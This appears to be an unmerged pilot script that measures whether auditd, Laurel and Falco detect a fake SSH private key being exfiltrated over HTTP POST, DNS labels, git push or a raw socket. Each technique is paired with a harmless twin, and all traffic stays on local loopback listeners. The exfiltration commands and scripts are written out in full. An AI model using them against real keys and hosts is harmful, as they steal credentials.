"""Pilot, never merged: which exfiltrations of a stolen key (HTTP POST, DNS labels, git push, a raw socket) do auditd
connect and send rules (read from Laurel's log, the product's reader, and from auditd's own log) and Falco's default
rules catch on a throwaway runner, and which fields separate each from a harmless twin?

Nothing leaves the runner: every destination is a listener this script starts on 127.0.0.x, the DNS lookups reach a
local DNS listener through a private mount namespace's resolv.conf, and the key is fake, made here. Each attack and its
twin use the same tool as an unprivileged user. Runs as root on a GitHub-hosted runner only (pilot-exfil.yml). Prints a
markdown table, also to $GITHUB_STEP_SUMMARY, and the matched Laurel records. CPU is orientation only (a runner, not
the host). Exit 1 when a positive control (auditd, Laurel, Falco) is not seen.
"""

from __future__ import annotations

import base64
import hashlib
import http.server
import json
import os
import pwd
import re
import shutil
import socket
import socketserver
import subprocess
import sys
import tarfile
import threading
import time
import urllib.request
from datetime import datetime
from pathlib import Path

REPO = Path(__file__).resolve().parents[2]
USER, HOME = "pilot", Path("/var/lib/pilot")
KEY = HOME / ".ssh/id_ed25519"
LAUREL_LOG = Path("/var/log/laurel/audit.log")
AUDIT_LOG = Path("/var/log/audit/audit.log")
FALCO_LOG = Path("/var/log/falco.jsonl")
LISTEN_LOG = Path("/var/log/pilot-listen.log")
FALCO_URL = "https://download.falco.org/packages/bin/x86_64/falco-0.45.2-x86_64.tar.gz"
# Learnt on a runner (the authoring sandbox cannot reach download.falco.org) and pinned: trust on first use.
FALCO_SHA256 = "b2e9961e51601095765c6c644329673e6af2f06c02357d0e77da0f680e4910da"
GAP = 1.5
SHM = Path("/dev/shm/.u")
DNS_CONF = Path("/etc/pilot-dns")
GIT = {"foreign": ("127.0.0.3", 9418), "own": ("127.0.0.1", 9419)}
DAEMONS: list[subprocess.Popen[bytes]] = []
FALCO: list[subprocess.Popen[bytes]] = []

DNS_SCRIPT = """import socket
print("resolv.conf", open("/etc/resolv.conf").read().split())
for name in {names}:
    try:
        socket.getaddrinfo(name, 53, socket.AF_INET)
    except socket.gaierror as err:
        print(name[:24], err)
"""
SCRIPTS = {
    "dns-a.py": DNS_SCRIPT.format(names=f"[open({str(KEY)!r}, 'rb').read().hex()[i * 60:i * 60 + 60]"
                                        " + '.%d.x.invalid' % i for i in range(4)]"),
    "dns-t.py": DNS_SCRIPT.format(names=["mirror.invalid", "security.invalid", "ppa.invalid", "pypi.invalid"]),
    "sock-a.py": f"import socket\ns = socket.create_connection(('127.0.0.4', 4444), timeout=5)\n"
                 f"s.sendall(open({str(KEY)!r}, 'rb').read())\ns.close()\n",
    "sock-t.py": "import urllib.request\n"
                 "urllib.request.urlopen('http://127.0.0.1:8080/simple/requests/', timeout=5).read()\n",
}


def user(*argv: str) -> list[str]:
    return ["runuser", "-u", USER, "--", *argv]


def in_dns_namespace(script: str) -> list[str]:
    """The script as the user in a mount namespace whose resolver is the local DNS listener, so no query can leave."""
    return ["unshare", "--mount", "--propagation", "private", "--", "sh", "-c",
            (f"mount --bind {DNS_CONF}/resolv.conf /etc/resolv.conf && mount --bind {DNS_CONF}/nsswitch.conf "
             f"/etc/nsswitch.conf && exec runuser -u {USER} -- python3 {SHM}/{script}")]


# technique: (attack argv, twin argv)
TECHNIQUES = {
    "HTTP POST": (user("curl", "-fsS", "-o", "/dev/null", "--data-binary", f"@{KEY}", "http://127.0.0.2:8443/upload"),
                  user("curl", "-fsS", "-o", f"{HOME}/pkg.deb", "http://127.0.0.1:8080/pool/main/p/pkg.deb")),
    "DNS labels": (in_dns_namespace("dns-a.py"), in_dns_namespace("dns-t.py")),
    "git push": (user("git", "-C", f"{HOME}/stolen", "push", "-q", "git://127.0.0.3:9418/r.git", "main"),
                 user("git", "-C", f"{HOME}/notes", "push", "-q", "git://127.0.0.1:9419/r.git", "main")),
    "raw socket": (user("python3", f"{SHM}/sock-a.py"), user("python3", f"{SHM}/sock-t.py")),
}


def sh(*argv: str, user: bool = False, check: bool = True) -> subprocess.CompletedProcess[str]:
    if user:
        argv = ("runuser", "-u", USER, "--", *argv)
    done = subprocess.run(argv, check=False, capture_output=True, text=True,
                          env={"PATH": "/usr/sbin:/usr/bin:/bin", "HOME": str(HOME)})
    if check and done.returncode:
        raise SystemExit(f"{' '.join(argv)}: exit {done.returncode}\n{done.stdout}{done.stderr}")
    return done


def diagnose(title: str, *argvs: tuple[str, ...]) -> None:
    print(f"DIAGNOSIS {title}")
    for argv in argvs:
        done = sh(*argv, check=False)
        print(f"$ {' '.join(argv)} (exit {done.returncode})\n{done.stdout.rstrip()}\n{done.stderr.rstrip()}")


def fetch(url: str, sha256: str, dest: Path) -> None:
    with urllib.request.urlopen(url, timeout=120) as resp:
        data = resp.read()
    got = hashlib.sha256(data).hexdigest()
    if got != sha256:
        raise SystemExit(f"{url}: sha256 {got}, want {sha256 or '(not pinned yet)'}")
    dest.write_bytes(data)


def install_laurel() -> None:
    pkgbuild = (REPO / "packaging/laurel/PKGBUILD").read_text()
    version = re.search(r"^pkgver=(\S+)$", pkgbuild, re.MULTILINE).group(1)
    sha = re.search(r"^sha256sums=\('([0-9a-f]{64})'\)$", pkgbuild, re.MULTILINE).group(1)
    url = (f"https://github.com/threathunters-io/laurel/releases/download/v{version}/"
           f"laurel-{version}-x86_64-glibc.tar.gz")
    fetch(url, sha, Path("/tmp/laurel.tgz"))
    with tarfile.open("/tmp/laurel.tgz") as tar:
        found = [m for m in tar.getmembers() if m.isfile() and m.name.endswith("bin/laurel")]
        if len(found) != 1:
            raise SystemExit(f"laurel tarball: want one */bin/laurel, have {tar.getnames()}")
        Path("/usr/local/bin/laurel").write_bytes(tar.extractfile(found[0]).read())
    Path("/usr/local/bin/laurel").chmod(0o755)
    sh("useradd", "--system", "--no-create-home", "--home-dir", "/var/log/laurel", "_laurel")
    sh("install", "-d", "-o", "_laurel", "-m", "0750", "/var/log/laurel")
    Path("/etc/laurel").mkdir()
    config = (REPO / "deploy/laurel/config.toml").read_text()
    config = config.replace('file = "unix:/run/balistid/collector.sock"', 'file = "audit.log"')
    Path("/etc/laurel/config.toml").write_text(config)
    plugin = (REPO / "deploy/auditd/laurel-plugin.conf").read_text().replace("/usr/bin/laurel", "/usr/local/bin/laurel")
    Path("/etc/audit/plugins.d").mkdir(parents=True)
    Path("/etc/audit/plugins.d/laurel.conf").write_text(plugin)
    sh("apt-get", "-qq", "update")
    sh("apt-get", "-qq", "install", "-y", "auditd")
    print("auditd", sh("dpkg-query", "-W", "-f", "${Version}", "auditd").stdout, "laurel", version,
          "git", sh("git", "--version").stdout.strip(), "curl", sh("curl", "--version").stdout.split("\n")[0])


def start_falco() -> str:
    """Returns why Falco did not start, or ""."""
    try:
        fetch(FALCO_URL, FALCO_SHA256, Path("/tmp/falco.tgz"))
        with tarfile.open("/tmp/falco.tgz") as tar:
            binary = [n for n in tar.getnames() if n.endswith("usr/bin/falco")]
        if len(binary) != 1:
            return f"falco tarball: want one */usr/bin/falco, have {binary}"
        strip = binary[0].removesuffix("usr/bin/falco").count("/")
        sh("tar", "-xzf", "/tmp/falco.tgz", "-C", "/", f"--strip-components={strip}")
    except SystemExit as err:
        return str(err)
    with open("/var/log/falco.stderr", "w") as log:
        try:
            FALCO.append(subprocess.Popen(
                ["/usr/bin/falco", "-o", "engine.kind=modern_ebpf", "-o", "json_output=true",
                 "-o", "buffered_outputs=false", "-o", "stdout_output.enabled=false",
                 "-o", "file_output.enabled=true", "-o", f"file_output.filename={FALCO_LOG}"],
                stdout=log, stderr=log))
        except OSError as err:
            return f"falco did not start: {err}"
    return ""


def falco_died() -> str:
    if FALCO and FALCO[0].poll() is not None:
        return f"falco exited {FALCO[0].returncode}: " + Path("/var/log/falco.stderr").read_text()[-600:]
    return ""


def prepare() -> None:
    """The user, its fake key, the attack scripts, the DNS namespace's files and the git repositories."""
    sh("useradd", "--create-home", "--home-dir", str(HOME), "--shell", "/bin/bash", USER)
    sh("install", "-d", "-m", "0700", "-o", USER, "-g", USER, str(KEY.parent))
    body = base64.encodebytes(os.urandom(300)).decode()
    KEY.write_text(f"-----BEGIN OPENSSH PRIVATE KEY-----\n{body}-----END OPENSSH PRIVATE KEY-----\n")
    KEY.chmod(0o600)
    shutil.chown(KEY, USER, USER)
    SHM.mkdir(mode=0o777)
    for name, source in SCRIPTS.items():
        (SHM / name).write_text(source)
    DNS_CONF.mkdir()
    (DNS_CONF / "resolv.conf").write_text("nameserver 127.0.0.6\noptions timeout:2 attempts:1\n")
    (DNS_CONF / "nsswitch.conf").write_text("passwd: files\ngroup: files\nshadow: files\nhosts: files dns\n")
    commit = ("-c", "user.name=pilot", "-c", "user.email=pilot@pilot.invalid", "commit", "-q", "-m", "add")
    for repo, src in (("stolen", str(KEY)), ("notes", "/etc/hostname")):
        sh("git", "init", "-q", "-b", "main", f"{HOME}/{repo}", user=True)
        sh("cp", src, f"{HOME}/{repo}/", user=True)
        sh("git", "-C", f"{HOME}/{repo}", "add", "-A", user=True)
        sh("git", "-C", f"{HOME}/{repo}", *commit, user=True)
    for name in GIT:
        sh("git", "init", "-q", "--bare", "-b", "main", f"/srv/pilot/{name}/r.git")
    print("host resolver:", sh("grep", "^hosts", "/etc/nsswitch.conf", check=False).stdout.strip(),
          sh("grep", "-v", "^#", "/etc/resolv.conf", check=False).stdout.split())


def start_listeners() -> None:
    """The HTTP, raw TCP and DNS listeners (this file's listen mode) and two git daemons, all as root on loopback."""
    with open("/var/log/pilot-listen.stderr", "w") as err:
        DAEMONS.append(subprocess.Popen(["python3", str(Path(__file__).resolve()), "listen", str(LISTEN_LOG)],
                                        stdout=err, stderr=err))
    for name, (addr, port) in GIT.items():
        with open(f"/var/log/pilot-git-{name}.log", "w") as log:
            DAEMONS.append(subprocess.Popen(
                ["git", "daemon", "--reuseaddr", "--export-all", "--enable=receive-pack", "--informative-errors",
                 f"--base-path=/srv/pilot/{name}", f"--listen={addr}", f"--port={port}"], stdout=log, stderr=log))
    want = {f"{addr}:{port}" for addr, port in GIT.values()}
    deadline = time.time() + 15
    while time.time() < deadline:
        listening = set(sh("ss", "-Hltn", check=False).stdout.split())
        if want <= listening and LISTEN_LOG.exists() and "ready" in LISTEN_LOG.read_text():
            return
        time.sleep(0.2)
    diagnose("listeners not up", ("ss", "-Hltnu"), ("cat", "/var/log/pilot-listen.stderr"),
             ("cat", "/var/log/pilot-git-foreign.log"), ("cat", "/var/log/pilot-git-own.log"))
    raise SystemExit("listeners not up within 15 s")


def load_rules() -> None:
    """One rule set per syscall: the first matching rule names the record, so keys must not overlap. Scoped to
    the user's uid, so the runner's own traffic does not crowd the windows."""
    uid = pwd.getpwnam(USER).pw_uid
    for arch in ("b64", "b32"):
        for syscalls, key in (("connect", "pilot-net"), ("sendto,sendmsg,sendmmsg", "pilot-send")):
            sh("auditctl", "-a", "always,exit", "-F", f"arch={arch}", "-S", syscalls, "-F", f"uid={uid}", "-k", key)


def complete_lines(path: Path) -> list[str]:
    """The log's lines without the last one while its writer has not ended it with a newline."""
    return path.read_text(errors="replace").split("\n")[:-1] if path.exists() else []


def sockaddr(b: bytes) -> str:
    """A kernel sockaddr as auditd logs it in hex, decoded for the families a key can leave by."""
    family = int.from_bytes(b[:2], "little")
    if family == socket.AF_INET and len(b) >= 8:
        return f"{socket.inet_ntop(socket.AF_INET, b[4:8])}:{int.from_bytes(b[2:4], 'big')}"
    if family == socket.AF_INET6 and len(b) >= 24:
        return f"[{socket.inet_ntop(socket.AF_INET6, b[8:24])}]:{int.from_bytes(b[2:4], 'big')}"
    if family == socket.AF_UNIX:
        path = b[2:]
        return "unix:@" + path[1:].split(b"\0")[0].decode(errors="replace") if path[:1] == b"\0" else \
               "unix:" + path.split(b"\0")[0].decode(errors="replace")
    return f"family {family}"


RAW_SYSCALL = re.compile(r'^type=SYSCALL msg=audit\((\d+\.\d+):(\d+)\):.* success=(\w+) exit=(-?\d+) .* exe="([^"]*)"'
                         r'.* key="([^"]*)"')
RAW_SADDR = re.compile(r"^type=SOCKADDR msg=audit\((\d+\.\d+):(\d+)\): saddr=([0-9A-Fa-f]+)")


def raw_records() -> list[dict]:
    """Each keyed SYSCALL record in auditd's own log with its SOCKADDR decoded."""
    calls, addrs = {}, {}
    for line in complete_lines(AUDIT_LOG):
        if m := RAW_SYSCALL.match(line):
            calls[m[2]] = {"t": float(m[1]), "success": m[3], "exit": m[4], "exe": m[5], "key": m[6]}
        elif m := RAW_SADDR.match(line):
            addrs[m[2]] = sockaddr(bytes.fromhex(m[3]))
    return [{**r, "dest": addrs.get(serial, "-")} for serial, r in calls.items()]


def laurel_records() -> list[tuple[float, str, dict]]:
    out = []
    for line in complete_lines(LAUREL_LOG):
        rec = json.loads(line)
        key = rec.get("SYSCALL", {}).get("key")
        for k in key if isinstance(key, list) else [key]:
            out.append((float(rec["ID"].split(":")[0]), k, rec))
    return out


def destination(value: object) -> str:
    """Laurel's decoded SOCKADDR, whatever nesting it has: addr:port, a path, or the compact JSON."""
    if isinstance(value, dict):
        if "addr" in value or "path" in value:
            return f"{value.get('addr', value.get('path'))}" + (f":{value['port']}" if "port" in value else "")
        for v in value.values():
            if (d := destination(v)) != "?":
                return d
    if isinstance(value, list):
        for v in value:
            if (d := destination(v)) != "?":
                return d
    return "?"


def laurel_fields(rec: dict) -> dict[str, str]:
    parent = rec.get("SPAWNED_BY") or rec.get("PPID") or {}
    dest = "-" if "SOCKADDR" not in rec else destination(rec["SOCKADDR"])
    if dest == "?":
        dest = json.dumps(rec["SOCKADDR"], separators=(",", ":"))[:80]
    return {
        "exe": str(rec.get("SYSCALL", {}).get("exe", "-")),
        "dest": dest,
        "parent": str(parent.get("exe") or parent.get("comm") or "-") if isinstance(parent, dict) else str(parent),
    }


def separate(attack: list[dict], twin: list[dict]) -> str:
    """Which of exe, decoded destination and parent differ between the attack's and the twin's connect records."""
    if not attack or not twin:
        return "no Laurel connect record on " + ("both sides" if not attack and not twin else
                                                 "the attack side" if not attack else "the twin side")
    out = []
    for field in ("exe", "dest", "parent"):
        a = sorted({laurel_fields(r)[field] for r in attack})
        t = sorted({laurel_fields(r)[field] for r in twin})
        out.append(f"{field} = {'/'.join(a)}" if a == t else f"**{field} {'/'.join(a)} vs {'/'.join(t)}**")
    return "; ".join(out)


def falco_alerts() -> list[tuple[float, str, str]]:
    out = []
    for line in complete_lines(FALCO_LOG):
        rec = json.loads(line)
        out.append((datetime.fromisoformat(rec["time"][:26] + "+00:00").timestamp(), rec["rule"],
                    str(rec.get("output_fields", {}).get("proc.name", "?"))))
    return out


def stop(name: str, signal: bool = True) -> None:
    """Ends a daemon so its buffered log is written (auditd flushes every 50 records, Laurel at exit)."""
    if signal:
        sh("pkill", "-TERM", "-x", name, check=False)
    deadline = time.time() + 15
    while time.time() < deadline and sh("pgrep", "-x", name, check=False).stdout:
        time.sleep(0.2)


def cpu_ticks() -> dict[str, int]:
    ticks = {}
    for name in ("auditd", "laurel", "falco"):
        for pid in sh("pgrep", "-x", name, check=False).stdout.split():
            fields = Path(f"/proc/{pid}/stat").read_text().rsplit(")", 1)[1].split()
            ticks[name] = ticks.get(name, 0) + int(fields[11]) + int(fields[12])
    return ticks


def main() -> int:
    install_laurel()
    prepare()
    start_listeners()
    falco_err = start_falco()
    load_rules()
    time.sleep(10 if not falco_err else 1)
    falco_err = falco_err or falco_died()
    if not sh("pgrep", "-x", "laurel", check=False).stdout:
        diagnose("laurel not running before the actions", ("pgrep", "-a", "auditd"), ("auditctl", "-s"),
                 ("cat", "/etc/audit/plugins.d/laurel.conf"), ("ls", "-l", "/var/log/laurel"))
    print("rules:", sh("auditctl", "-l").stdout)
    windows: list[tuple[str, str, float, float, int]] = []

    def act(name: str, label: str, argv: list[str], show: bool = True) -> None:
        t0 = time.time()
        done = sh(*argv, check=False)
        time.sleep(GAP)
        windows.append((name, label, t0, time.time(), done.returncode))
        if done.returncode:
            print(f"{name} {label}: exit {done.returncode}\n{done.stdout}{done.stderr}")
            diagnose(f"{name} {label} failed", ("tail", "-n", "5", str(LISTEN_LOG)),
                     ("tail", "-n", "5", "/var/log/pilot-listen.stderr"),
                     ("tail", "-n", "5", "/var/log/pilot-git-foreign.log"),
                     ("tail", "-n", "5", "/var/log/pilot-git-own.log"))
        elif show and done.stdout.strip():
            print(f"{name} {label}: {done.stdout.strip()[:400]}")

    act("control", "auditd", user("python3", "-c",
                                  "import socket; socket.create_connection(('127.0.0.5', 5555), 5).close()"))
    act("control", "falco", ["cat", "/etc/shadow"], show=False)
    c0, t_start = cpu_ticks(), time.time()
    for name, (attack, twin) in TECHNIQUES.items():
        act(name, "attack", attack)
        act(name, "twin", twin)
    elapsed, c1 = time.time() - t_start, cpu_ticks()
    hz = os.sysconf("SC_CLK_TCK")
    cpu = ", ".join(f"{n} {(c1[n] - c0.get(n, 0)) / hz / elapsed * 100:.2f} %" for n in c1)
    stop("falco")
    stop("auditd")
    stop("laurel", signal=False)  # it exits on auditd's end of stream
    for daemon in DAEMONS:
        daemon.terminate()
    return report(windows, falco_err, f"CPU over {elapsed:.0f} s (runner, orientation only): {cpu}")


def report(windows: list[tuple[str, str, float, float, int]], falco_err: str, cpu: str) -> int:
    raw, laurel, falco = raw_records(), laurel_records(), falco_alerts()
    cells, records = {}, {}
    for name, label, t0, t1, rc in windows:
        r = [x for x in raw if t0 - 0.01 <= x["t"] < t1]
        lr = [(k, rec) for t, k, rec in laurel if t0 - 0.01 <= t < t1]
        f = [x for x in falco if t0 - 0.01 <= x[0] < t1]
        nets = [x for x in r if x["key"] == "pilot-net"]
        sends = [x for x in r if x["key"] == "pilot-send"]
        auditd = (f"+{(min(x['t'] for x in r) - t0) * 1000:.0f} ms, {len(nets)} connect "
                  f"({', '.join(sorted({x['dest'] for x in nets})) or '-'}), {len(sends)} send" if r else "quiet")
        cells[name, label] = {
            "auditd": (f"action failed (exit {rc}); " if rc else "") + auditd,
            "nets": nets,
            "laurel": len(lr),
            "laurel_net": [rec for k, rec in lr if k == "pilot-net"],
            "falco": "not running" if falco_err else
                     f"+{(min(f)[0] - t0) * 1000:.0f} ms {'; '.join(sorted({f'{x[1]} ({x[2]})' for x in f}))}" if f
                     else "quiet",
        }
        records[f"{name} {label}"] = [rec for _, rec in lr]
    ctl_a, ctl_f = cells["control", "auditd"], cells["control", "falco"]
    lines = [f"controls: auditd {ctl_a['auditd']}, Laurel {ctl_a['laurel']} records, falco {ctl_f['falco']}"
             + (f" ({falco_err})" if falco_err else ""), "",
             ("| technique | auditd attack | auditd twin | Laurel records a/t | Falco attack | Falco twin | "
              "fields that separate attack from twin (Laurel connect records) |"),
             "|---|---|---|---|---|---|---|"]
    for name in TECHNIQUES:
        a, t = cells[name, "attack"], cells[name, "twin"]
        lines.append(f"| {name} | {a['auditd']} | {t['auditd']} | {a['laurel']}/{t['laurel']} | {a['falco']} | "
                     f"{t['falco']} | {separate(a['laurel_net'], t['laurel_net'])} |")
    lines += ["", (f"auditd times are from the event's own clock to the action's start; connect destinations are "
                   f"decoded from auditd's raw SOCKADDR. {cpu}. auditd {len(raw)} keyed records, Laurel {len(laurel)}, "
                   f"Falco {len(falco)} alerts in all.")]
    table = "\n".join(lines)
    print(table)
    if summary := os.environ.get("GITHUB_STEP_SUMMARY"):
        Path(summary).write_text(table + "\n")
    print_delivery()
    print("::group::Laurel records per action")
    print(json.dumps(records, indent=1))
    print("::endgroup::")
    return controls_failed(ctl_a, ctl_f, falco_err)


def print_delivery() -> None:
    """What reached each listener, so a quiet cell is not an attack that never ran, and the proof nothing left."""
    print("listener log (all DNS answered here, NXDOMAIN; the namespace's resolv.conf names only 127.0.0.6):")
    print(LISTEN_LOG.read_text() if LISTEN_LOG.exists() else "(no listener log)")
    dns = [x for x in complete_lines(LISTEN_LOG) if " dns " in x and x.endswith(".x.invalid")]
    if len(dns) != 4:
        diagnose(f"the local DNS listener saw {len(dns)} of 4 attack lookups", ("cat", "/var/log/pilot-listen.stderr"),
                 ("cat", f"{DNS_CONF}/resolv.conf"), ("ss", "-Hlun"))
    for name in GIT:
        done = sh("git", "--git-dir", f"/srv/pilot/{name}/r.git", "log", "--oneline", "--stat", "-1", "main",
                  check=False)
        print(f"git {name}:", done.stdout.strip() or done.stderr.strip())


def controls_failed(ctl_a: dict, ctl_f: dict, falco_err: str) -> int:
    failed = 0
    if "127.0.0.5:5555" not in {x["dest"] for x in ctl_a["nets"]}:
        failed = 1
        diagnose("auditd control: no connect record to 127.0.0.5:5555 in auditd's log", ("auditctl", "-l"),
                 ("auditctl", "-s"), ("pgrep", "-a", "auditd"), ("tail", "-n", "20", str(AUDIT_LOG)))
    if not ctl_a["laurel"]:
        failed = 1
        diagnose("Laurel control: no record in the control window", ("pgrep", "-a", "laurel"),
                 ("ls", "-l", "/var/log/laurel"), ("tail", "-n", "3", str(LAUREL_LOG)),
                 ("cat", "/etc/audit/plugins.d/laurel.conf"), ("journalctl", "-u", "auditd", "-n", "30", "--no-pager"))
    if falco_err or ctl_f["falco"] == "quiet":
        failed = 1
        diagnose(f"Falco control: {falco_err or 'no alert for a root read of /etc/shadow'}", ("pgrep", "-a", "falco"),
                 ("tail", "-n", "30", "/var/log/falco.stderr"), ("ls", "-l", str(FALCO_LOG)))
    return failed


def listen(log_path: Path) -> None:
    """The loopback destinations: an HTTP mirror and an unusual HTTP host, raw TCP sinks and a DNS server that
    answers NXDOMAIN to everything. Each request is one line in the log; the bodies are counted, not kept."""
    lock = threading.Lock()

    def note(line: str) -> None:
        with lock, open(log_path, "a") as log:
            log.write(f"{time.time():.3f} {line}\n")

    class Http(http.server.BaseHTTPRequestHandler):
        def reply(self, body: bytes) -> None:
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_GET(self) -> None:
            note(f"http GET {self.server.server_address[0]}:{self.server.server_address[1]} {self.path}")
            self.reply(b"pilot mirror file\n" * 64)

        def do_POST(self) -> None:
            n = len(self.rfile.read(int(self.headers.get("Content-Length", "0"))))
            note(f"http POST {self.server.server_address[0]}:{self.server.server_address[1]} {self.path} {n} bytes")
            self.reply(b"ok\n")

        def log_message(self, *args: object) -> None:
            pass

    class Raw(socketserver.BaseRequestHandler):
        def handle(self) -> None:
            self.request.settimeout(5)
            n = 0
            try:
                while chunk := self.request.recv(65536):
                    n += len(chunk)
            except OSError as err:
                note(f"tcp error {err}")
            note(f"tcp {self.server.server_address[0]}:{self.server.server_address[1]} {n} bytes")

    class Dns(socketserver.BaseRequestHandler):
        def handle(self) -> None:
            data, sock = self.request
            labels, i = [], 12
            while i < len(data) and data[i]:
                labels.append(data[i + 1:i + 1 + data[i]].decode(errors="replace"))
                i += 1 + data[i]
            note("dns " + ".".join(labels))
            sock.sendto(data[:2] + b"\x81\x83\x00\x01\x00\x00\x00\x00\x00\x00" + data[12:i + 5], self.client_address)

    socketserver.TCPServer.allow_reuse_address = True
    servers = [http.server.ThreadingHTTPServer(("127.0.0.1", 8080), Http),
               http.server.ThreadingHTTPServer(("127.0.0.2", 8443), Http),
               socketserver.ThreadingTCPServer(("127.0.0.4", 4444), Raw),
               socketserver.ThreadingTCPServer(("127.0.0.5", 5555), Raw),
               socketserver.ThreadingUDPServer(("127.0.0.6", 53), Dns)]
    for server in servers:
        threading.Thread(target=server.serve_forever, daemon=True).start()
    note("ready")
    threading.Event().wait()


if __name__ == "__main__":
    if sys.argv[1:2] == ["listen"]:
        listen(Path(sys.argv[2]))
    else:
        sys.exit(main())
